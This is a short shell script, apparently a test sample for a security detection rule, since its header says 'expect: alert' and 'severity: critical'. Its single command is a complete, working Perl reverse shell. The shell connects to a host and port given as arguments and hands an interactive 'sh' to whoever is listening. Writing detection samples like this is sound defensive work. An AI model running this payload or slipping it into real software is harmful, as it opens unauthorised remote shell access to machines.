#!/bin/sh
# @file perl-socket-exec.sh
# @brief Perl connects, reopens its standard descriptors on the connection and becomes sh.
# @author Santiago Caicedo
#
# source: revshells.com, Perl
# mode: reverse-tcp
# needs: perl
# expect: alert
# rule: R1
# severity: critical

exec perl -e 'use Socket;$i=shift;$p=shift;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("sh -i");};' "$1" "$2"
